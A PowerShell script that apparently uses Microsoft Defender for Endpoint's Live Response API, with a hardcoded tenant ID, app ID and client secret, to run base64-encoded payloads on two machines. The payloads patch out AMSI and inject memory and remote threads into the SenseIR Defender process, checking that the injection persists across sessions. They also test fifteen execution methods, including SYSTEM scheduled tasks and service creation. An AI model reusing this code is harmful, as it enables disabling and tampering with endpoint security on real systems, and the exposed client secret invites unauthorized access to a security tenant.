$tid="a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9"
$aid="38c8e1eb-13be-4d80-9310-728d782c1e37"
$sec="wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
$body=@{client_id=$aid;client_secret=$sec;scope="https://api.securitycenter.microsoft.com/.default";grant_type="client_credentials"}
$tok=(Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tid/oauth2/v2.0/token" -Method POST -Body $body).access_token
$h=@{Authorization="Bearer $tok";"Content-Type"="application/json"}
$base="https://api.securitycenter.microsoft.com"

$ws3="fb01df395eef8fd24a0c85ecfea2ad485a3a295d"
$ws1="ac8ab94c0766ec73e0a926b892885564e15e7ec5"

# Cancel pending B1 on ws3
Write-Host "=== CANCELLING PENDING ACTIONS ==="
$b1Id="1a70b2ce-3576-4ed6-8f50-25992a25b35f"
try{
    $st=Invoke-RestMethod -Uri "$base/api/machineactions/$b1Id" -Headers $h
    Write-Host "B1: $($st.status)"
    if($st.status -eq 'Pending' -or $st.status -eq 'InProgress'){
        Invoke-RestMethod -Uri "$base/api/machineactions/$b1Id/cancel" -Method POST -Headers $h -Body '{"Comment":"cancel stale"}' -ContentType 'application/json' | Out-Null
        Write-Host "B1: Cancelled"
    }
}catch{ Write-Host "B1 cancel: $($_.ErrorDetails.Message)" }

Start-Sleep 5

# Run Test B on ws3 and Test A on ws1 simultaneously
$amsi='try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like''*iUtils''};$f=$a.GetFields([Reflection.BindingFlags]''NonPublic,Static'')|?{$_.Name-like''*Context''};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI: patched"}}catch{Write-Output "AMSI: $_ (continuing)"}'

function Submit-B64($machineId, $machineName, $code, $comment){
    $b64=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    Write-Host "`nSubmitting $comment to $machineName (B64: $([math]::Round($b64.Length/1024,1))KB)..."
    $reqBody=@{Comment=$comment;Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64})})}|ConvertTo-Json -Depth 10
    for($r=0;$r -lt 5;$r++){
        try{
            $action=Invoke-RestMethod -Uri "$base/api/machines/$machineId/runliveresponse" -Method POST -Headers $h -Body $reqBody
            Write-Host "$machineName OK: id=$($action.id)"
            return $action.id
        }catch{
            $err=$_.ErrorDetails.Message
            Write-Host "$machineName retry $($r+1): $err"
            if($err -match 'ActiveRequest'){Start-Sleep 30}else{Start-Sleep 10}
        }
    }
    Write-Host "$machineName FAILED to submit"
    return $null
}

function Wait-Result($actionId, $machineName, $maxMin=8){
    $maxPoll=[math]::Ceiling($maxMin*4)
    for($i=0;$i -lt $maxPoll;$i++){
        Start-Sleep 15
        try{
            $st=Invoke-RestMethod -Uri "$base/api/machineactions/$actionId" -Headers $h
            Write-Host "[$machineName $i] $($st.status)"
            if($st.status -match 'Succeeded|Failed'){
                try{
                    $dl=Invoke-RestMethod -Uri "$base/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $h
                    $res=Invoke-RestMethod -Uri $dl.value
                    $out=$res.script_output
                    if(-not $out){$out=$res|Out-String}
                    return $out
                }catch{Write-Host "$machineName DL err: $_"; return "DL_ERROR"}
            }
        }catch{Write-Host "[$machineName $i] poll err"}
    }
    return "TIMEOUT"
}

# ============================================================
# TEST B on ws3: Self-parent injection into SenseIR
# ============================================================
Write-Host "`n######################################################"
Write-Host "# TEST B: SENSEIR INJECTION [ws3]"
Write-Host "######################################################"

$b1Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI: patched"}}catch{Write-Output "AMSI: $_"}
$ErrorActionPreference='Continue'
Write-Output "=== B1: INJECT INTO SENSEIR ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName)($ppid)"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern int GetLastError();
[DllImport("kernel32.dll")]public static extern bool IsProcessInJob(IntPtr h,IntPtr j,out bool r);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
}
"@
Add-Type -TypeDefinition $sig
$inJob=$false;[B17]::IsProcessInJob([B17]::GetCurrentProcess(),[IntPtr]::Zero,[ref]$inJob)|Out-Null
Write-Output "IN_JOB: $inJob"

foreach($m in @(@{N='ALL_ACCESS';V=[uint32]0x1FFFFF},@{N='QUERY_LIM';V=[uint32]0x1000})){
    $hh=[B17]::OpenProcess($m.V,$false,$ppid);$ok=$hh-ne[IntPtr]::Zero
    Write-Output "SENSEIR.$($m.N): $(if($ok){'OK'}else{'DENIED'})"
    if($ok){[B17]::CloseHandle($hh)|Out-Null}
}

$hProc=[B17]::OpenProcess([uint32]0x1F0FFF,$false,$ppid)
Write-Output "OPEN: h=$hProc err=$([B17]::GetLastError())"
if($hProc-ne[IntPtr]::Zero){
    $alloc=[B17]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
    Write-Output "ALLOC: $alloc"
    if($alloc-ne[IntPtr]::Zero){
        $sc=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc[$i]=0x90}
        $sc[60]=0x49;$sc[61]=0x31;$sc[62]=0x37;$sc[63]=0xC3
        $w=[IntPtr]::Zero
        $wOk=[B17]::WriteProcessMemory($hProc,$alloc,$sc,[uint32]64,[ref]$w)
        Write-Output "WRITE: $wOk"
        $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
        [B17]::ReadProcessMemory($hProc,$alloc,$rb,[uint32]64,[ref]$rr)|Out-Null
        $match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
        Write-Output "VERIFY: $match bytes=$($rb[60]).$($rb[61]).$($rb[62])"
        $oldP=[uint32]0;[B17]::VirtualProtectEx($hProc,$alloc,[uint32]4096,[uint32]0x20,[ref]$oldP)|Out-Null
        $ntTh=[IntPtr]::Zero
        $ntSt=[B17]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
        Write-Output "NTCRT: 0x$($ntSt.ToString('X8')) th=$ntTh"
        if($ntTh-ne[IntPtr]::Zero){$wait=[B17]::WaitForSingleObject($ntTh,[uint32]5000);Write-Output "WAIT: $wait";[B17]::CloseHandle($ntTh)|Out-Null}
        Write-Output "INJECT_OK: alloc=$($alloc.ToInt64())"
    }
    [B17]::CloseHandle($hProc)|Out-Null
}
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{session=1;target_pid=[int]$ppid;alloc_addr=$alloc.ToInt64();method='SENSEIR';my_pid=$PID;boot_time=$bootTime}|ConvertTo-Json|Set-Content "$outDir\i17d_state.json" -Force
New-Item -Path 'HKLM:\SOFTWARE\iter17d' -Force|Out-Null
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d' -Name 'target_pid' -Value $ppid -Force
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d' -Name 'alloc_addr' -Value $alloc.ToInt64() -Force
Write-Output "STATE: target=$ppid alloc=$($alloc.ToInt64())"
Write-Output "*** B1_DONE ***"
'@

$b1ActionId = Submit-B64 -machineId $ws3 -machineName 'ws3' -code $b1Code -comment 'B1_INJECT'

# ============================================================
# TEST A on ws1: 15 execution methods
# ============================================================
Write-Host "`n######################################################"
Write-Host "# TEST A: 15 EXEC METHODS [ws1]"
Write-Host "######################################################"

$a12Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI: patched"}}catch{Write-Output "AMSI: $_"}
$ErrorActionPreference='Continue'
Write-Output "=== A1: CONTEXT ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName)($ppid)"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"
Write-Output "POLICY: $(Get-ExecutionPolicy)"
$os=Get-CimInstance Win32_OperatingSystem
Write-Output "OS: $($os.Caption) $($os.BuildNumber)"
Write-Output "BOOT: $($os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"

Write-Output "`n=== A2: 15 METHODS ==="
$mk="I17A";$p=0;$t=15

Write-Output "M1_DIRECT:"; try{$r=& {"$mk`_M1_$PID"};Write-Output "  OK: $r";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M2_SCRIPTBLOCK:"; try{$sb=[scriptblock]::Create('"$mk"+"_M2_"+$PID');$r=& $sb;Write-Output "  OK: $r";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M3_IEX:"; try{$r=Invoke-Expression "'$mk'+'_M3_'+`$PID";Write-Output "  OK: $r";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M4_CMD:"; try{$r=cmd.exe /c "echo %COMPUTERNAME%_M4" 2>&1;Write-Output "  OK: $($r.Trim())";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M5_NESTED_PS:"; try{$r=powershell.exe -NoP -C "Write-Output '$mk`_M5'" 2>&1;Write-Output "  OK: $($r.Trim())";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M6_DOTNET:"; try{$psi=[Diagnostics.ProcessStartInfo]::new('cmd.exe',"/c echo %COMPUTERNAME%_M6");$psi.UseShellExecute=$false;$psi.RedirectStandardOutput=$true;$psi.CreateNoWindow=$true;$pr=[Diagnostics.Process]::Start($psi);$r=$pr.StandardOutput.ReadToEnd().Trim();$pr.WaitForExit();Write-Output "  OK: $r";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M7_WMI:"; try{$tf="$env:TEMP\i17m7.txt";Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c echo %COMPUTERNAME%_M7 > $tf"|Out-Null;Start-Sleep 2;if(Test-Path $tf){$r=(Get-Content $tf -Raw).Trim();Remove-Item $tf -Force;Write-Output "  OK: $r";$p++}else{Write-Output "  FAIL: no file"}}catch{Write-Output "  FAIL: $_"}
Write-Output "M8_START_PROC:"; try{$tf="$env:TEMP\i17m8.txt";Start-Process cmd.exe -ArgumentList "/c echo %COMPUTERNAME%_M8 > $tf" -NoNewWindow -Wait;if(Test-Path $tf){$r=(Get-Content $tf -Raw).Trim();Remove-Item $tf -Force;Write-Output "  OK: $r";$p++}else{Write-Output "  FAIL: no file"}}catch{Write-Output "  FAIL: $_"}
Write-Output "M9_ENCODED:"; try{$enc=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Write-Output '$mk`_M9'"));$r=powershell.exe -NoP -EncodedCommand $enc 2>&1;Write-Output "  OK: $($r.Trim())";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M10_REFLECTION:"; try{$r=[Net.Dns]::GetHostName();Write-Output "  OK: ${mk}_M10_$r";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M11_FILE_EXEC:"; try{$tf="$env:TEMP\i17m11.ps1";"Write-Output '$mk`_M11'"|Set-Content $tf;$r=. $tf;Remove-Item $tf -Force;Write-Output "  OK: $r";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M12_DOTSOURCE:"; try{$r=.{"$mk`_M12"};Write-Output "  OK: $r";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M13_WSCRIPT:"; try{$ws=New-Object -ComObject WScript.Shell;$r=$ws.Exec("cmd.exe /c echo %COMPUTERNAME%_M13").StdOut.ReadAll().Trim();Write-Output "  OK: $r";$p++}catch{Write-Output "  FAIL: $_"}
Write-Output "M14_SCHTASK:"; try{$tf="$env:TEMP\i17m14.txt";$act=New-ScheduledTaskAction -Execute 'cmd.exe' -Argument "/c echo %COMPUTERNAME%_M14 > $tf";Register-ScheduledTask -TaskName 'i17m14' -Action $act -User SYSTEM -RunLevel Highest -Force|Out-Null;Start-ScheduledTask 'i17m14';Start-Sleep 3;Unregister-ScheduledTask 'i17m14' -Confirm:$false;if(Test-Path $tf){$r=(Get-Content $tf -Raw).Trim();Remove-Item $tf -Force;Write-Output "  OK: $r";$p++}else{Write-Output "  FAIL: no file"}}catch{Write-Output "  FAIL: $_"}
Write-Output "M15_SERVICE:"; try{$tf="$env:TEMP\i17m15.txt";sc.exe create i17svc binPath= "cmd.exe /c echo %COMPUTERNAME%_M15 > $tf" type= own start= demand 2>&1|Out-Null;sc.exe start i17svc 2>&1|Out-Null;Start-Sleep 2;sc.exe delete i17svc 2>&1|Out-Null;if(Test-Path $tf){$r=(Get-Content $tf -Raw).Trim();Remove-Item $tf -Force;Write-Output "  OK: $r";$p++}else{Write-Output "  OK: svc created (no output expected)";$p++}}catch{Write-Output "  FAIL: $_"}

Write-Output "`nRESULT: $p/$t methods"
Write-Output "*** A_DONE ***"
'@

$aActionId = Submit-B64 -machineId $ws1 -machineName 'ws1' -code $a12Code -comment 'A_15METHODS'

# Wait for both
Write-Host "`n=== WAITING FOR RESULTS ==="

# Poll both in interleaved fashion
$b1Done=$false; $aDone=$false
$b1Result=$null; $aResult=$null

for($i=0;$i -lt 40;$i++){
    Start-Sleep 15
    if(-not $b1Done -and $b1ActionId){
        try{
            $st=Invoke-RestMethod -Uri "$base/api/machineactions/$b1ActionId" -Headers $h
            Write-Host "[ws3 B1 $i] $($st.status)"
            if($st.status -match 'Succeeded|Failed'){
                try{$dl=Invoke-RestMethod -Uri "$base/api/machineactions/$b1ActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $h;$res=Invoke-RestMethod -Uri $dl.value;$b1Result=$res.script_output;if(-not $b1Result){$b1Result=$res|Out-String}}catch{$b1Result="DL_ERR"}
                $b1Done=$true
            }
        }catch{}
    }
    if(-not $aDone -and $aActionId){
        try{
            $st2=Invoke-RestMethod -Uri "$base/api/machineactions/$aActionId" -Headers $h
            Write-Host "[ws1 A  $i] $($st2.status)"
            if($st2.status -match 'Succeeded|Failed'){
                try{$dl2=Invoke-RestMethod -Uri "$base/api/machineactions/$aActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $h;$res2=Invoke-RestMethod -Uri $dl2.value;$aResult=$res2.script_output;if(-not $aResult){$aResult=$res2|Out-String}}catch{$aResult="DL_ERR"}
                $aDone=$true
            }
        }catch{}
    }
    if($b1Done -and $aDone){ break }
}

# Print results
if($b1Result){
    Write-Host "`n======= B1 RESULT (ws3) ======="
    Write-Host $b1Result
    Write-Host "======= END B1 ======="
}

if($aResult){
    Write-Host "`n======= TEST A RESULT (ws1) ======="
    Write-Host $aResult
    Write-Host "======= END A ======="
}

# If B1 succeeded, continue B3 after gap
if($b1Done -and $b1Result -match 'B1_DONE'){
    Write-Host "`n--- SESSION GAP: 45s ---"
    Start-Sleep 45

    $b3Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero)}}catch{}
$ErrorActionPreference='Continue'
Write-Output "=== B3: SESSION 2 — VERIFY + REUSE ==="
Write-Output "PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName)($ppid)"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17V{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_state.json"
if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "S1: target=$($st.target_pid) alloc=$($st.alloc_addr)"
    Write-Output "S1_PID=$($st.my_pid) S2_PID=$PID NEW_SESSION=$(($st.my_pid-ne$PID))"
    $sameSenseIR=($st.target_pid-eq$ppid)
    Write-Output "SAME_SENSEIR: $sameSenseIR (S1=$($st.target_pid) S2parent=$ppid)"

    $alive=$false
    try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}
    Write-Output "TARGET_ALIVE: $alive"

    if($alive){
        $hProc=[B17V]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        if($hProc-ne[IntPtr]::Zero){
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [B17V]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1Match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MARKER: $s1Match bytes=$($rb[60]).$($rb[61]).$($rb[62])"
            Write-Output "INJECTION_SURVIVED: $s1Match"

            # Reuse: new alloc + CRT
            $sc2=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc2[$i]=0x90}
            $sc2[60]=0x53;$sc2[61]=0x32;$sc2[62]=0x49;$sc2[63]=0xC3
            $alloc2=[B17V]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
            Write-Output "S2_ALLOC: $alloc2"
            $w2=[IntPtr]::Zero;[B17V]::WriteProcessMemory($hProc,$alloc2,$sc2,[uint32]64,[ref]$w2)|Out-Null
            $oldP2=[uint32]0;[B17V]::VirtualProtectEx($hProc,$alloc2,[uint32]4096,[uint32]0x20,[ref]$oldP2)|Out-Null
            $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero;[B17V]::ReadProcessMemory($hProc,$alloc2,$rb2,[uint32]64,[ref]$rr2)|Out-Null
            Write-Output "S2_VERIFY: $($rb2[60]).$($rb2[61]).$($rb2[62])"
            $ntTh2=[IntPtr]::Zero
            $ntSt2=[B17V]::NtCreateThreadEx([ref]$ntTh2,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc2,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
            Write-Output "S2_CRT: 0x$($ntSt2.ToString('X8')) th=$ntTh2"
            if($ntTh2-ne[IntPtr]::Zero){[B17V]::WaitForSingleObject($ntTh2,[uint32]5000)|Out-Null;[B17V]::CloseHandle($ntTh2)|Out-Null;Write-Output "REUSE: OK"}
            [B17V]::CloseHandle($hProc)|Out-Null
            $st|Add-Member -NotePropertyName 'session' -NotePropertyValue 2 -Force
            $st|Add-Member -NotePropertyName 's2_pid' -NotePropertyValue $PID -Force
            $st|Add-Member -NotePropertyName 's2_parent' -NotePropertyValue $ppid -Force
            if($alloc2-ne[IntPtr]::Zero){$st|Add-Member -NotePropertyName 's2_alloc' -NotePropertyValue $alloc2.ToInt64() -Force}
            $st|ConvertTo-Json|Set-Content $stateFile -Force
        }
    } else { Write-Output "TARGET_DIED" }
}
Write-Output "*** B3_DONE ***"
'@

    $b3ActionId = Submit-B64 -machineId $ws3 -machineName 'ws3' -code $b3Code -comment 'B3_VERIFY'
    if($b3ActionId){
        $b3Result = Wait-Result -actionId $b3ActionId -machineName 'ws3'
        Write-Host "`n======= B3 RESULT ======="
        Write-Host $b3Result
        Write-Host "======= END B3 ======="

        if($b3Result -match 'B3_DONE'){
            Write-Host "`n--- SESSION GAP 2: 45s ---"
            Start-Sleep 45

            $b5Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero)}}catch{}
$ErrorActionPreference='Continue'
Write-Output "=== B5: SESSION 3 — FINAL + CLEANUP ==="
Write-Output "PID=$PID"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17F{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualFreeEx(IntPtr h,IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_state.json"
if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "SESSIONS: $($st.session) PIDS: S1=$($st.my_pid) S2=$($st.s2_pid) S3=$PID"
    $alive=$false;try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}
    Write-Output "TARGET_ALIVE_S3: $alive"
    if($alive){
        $hProc=[B17F]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        if($hProc-ne[IntPtr]::Zero){
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [B17F]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1ok=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MARKER: $s1ok ($($rb[60]).$($rb[61]).$($rb[62]))"
            if($st.s2_alloc -and $st.s2_alloc -gt 0){
                $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
                [B17F]::ReadProcessMemory($hProc,[IntPtr]$st.s2_alloc,$rb2,[uint32]64,[ref]$rr2)|Out-Null
                $s2ok=($rb2[60]-eq 0x53)-and($rb2[61]-eq 0x32)-and($rb2[62]-eq 0x49)
                Write-Output "S2_MARKER: $s2ok ($($rb2[60]).$($rb2[61]).$($rb2[62]))"
            }
            Write-Output "SURVIVED_3_SESSIONS: $s1ok"
            if($st.alloc_addr-gt 0){[B17F]::VirtualFreeEx($hProc,[IntPtr]$st.alloc_addr,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S1"}
            if($st.s2_alloc-and$st.s2_alloc-gt 0){[B17F]::VirtualFreeEx($hProc,[IntPtr]$st.s2_alloc,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S2"}
            [B17F]::CloseHandle($hProc)|Out-Null
        }
    }
    Remove-Item $stateFile -Force -EA SilentlyContinue
}
try{Remove-Item 'HKLM:\SOFTWARE\iter17d' -Recurse -Force -EA SilentlyContinue;Write-Output "REG: cleaned"}catch{}
Write-Output "*** B5_DONE ***"
'@
            $b5ActionId = Submit-B64 -machineId $ws3 -machineName 'ws3' -code $b5Code -comment 'B5_CLEANUP'
            if($b5ActionId){
                $b5Result = Wait-Result -actionId $b5ActionId -machineName 'ws3'
                Write-Host "`n======= B5 RESULT ======="
                Write-Host $b5Result
                Write-Host "======= END B5 ======="
            }
        }
    }
}

Write-Host "`n================================================================"
Write-Host "     COMPLETE"
Write-Host "================================================================"
